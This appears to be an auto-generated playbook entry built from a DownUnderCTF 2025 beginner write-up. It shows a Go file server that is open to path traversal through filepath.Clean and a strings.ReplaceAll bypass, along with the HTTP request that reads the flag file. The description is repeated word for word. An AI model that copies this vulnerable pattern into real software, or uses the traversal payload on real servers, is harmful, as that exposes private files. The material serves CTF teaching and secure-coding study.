# secure email attachments

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E71CD6FE533067EB`
> Repository: downunderctf/Challenges_2025_Public
> Original path: beginner/secure_email_attachments/solve/WRITEUP.md
> Source: https://github.com/downunderctf/Challenges_2025_Public/blob/f423ae945ddb8370bbb4ca86c425dd8b9ed6a33b/beginner/secure_email_attachments/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Challenges 2025 Public
**Difficulty:** 

## Description

secure email attachments ============ Challengers are provided the following golang code. The main issue is the use of filepath.Clean to *sanitise* the user provided file path. filepath.Clean and path.Clean have a misleading file name and do not *clean* paths that do not start with /. So you can perform a directory traversal attack starting a path with ../../. This is a common mistake golang developers make when handling user controllable path inputs. However, there is a validation check ensuring that no .. sequences exist in the provided path. This can be bypassed by abusing the strings.ReplaceAll(p, "/attachments", "") by inserting /attachments in between .. characters. The final payload to read the flag using Burp Suite Repeater.

## Concept

secure email attachments ============ Challengers are provided the following golang code. The main issue is the use of filepath.Clean to *sanitise* the user provided file path. filepath.Clean and path.Clean have a misleading file name and do not *clean* paths that do not start with /. So you can perform a directory traversal attack starting a path with ../../. This is a common mistake golang developers make when handling user controllable path inputs. However, there is a validation check ensuring that no .. sequences exist in the provided path. This can be bypassed by abusing the strings.ReplaceAll(p, "/attachments", "") by inserting /attachments in between .. characters. The final payload to read the flag using Burp Suite Repeater.

## Objective

Reproduce the documented solution for secure email attachments and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

burpsuite, strings, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```go
func main() {
	r := gin.Default()

	r.GET("/*path", func(c *gin.Context) {
		p := c.Param("path")
		if strings.Contains(p, "..") {
			c.AbortWithStatus(400)
			c.String(400, "URL path cannot contain \"..\"")
			return
		}
		// Some people were confused and were putting /attachments in the URLs. This fixes that
		cleanPath := filepath.Join("./attachments", filepath.Clean(strings.ReplaceAll(p, "/attachments", "")))
		http.ServeFile(c.Writer, c.Request, cleanPath)
	})

	r.Run("0.0.0.0:1337")
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```go
GET /attachments./attachments./attachments/./attachments./attachments/etc/flag.txt HTTP/1.1
Host: 127.0.0.1:1337
```

## Source

- Repository: `downunderctf/Challenges_2025_Public`
- Path: `beginner/secure_email_attachments/solve/WRITEUP.md`
- Commit: `f423ae945ddb8370bbb4ca86c425dd8b9ed6a33b`
- URL: https://github.com/downunderctf/Challenges_2025_Public/blob/f423ae945ddb8370bbb4ca86c425dd8b9ed6a33b/beginner/secure_email_attachments/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
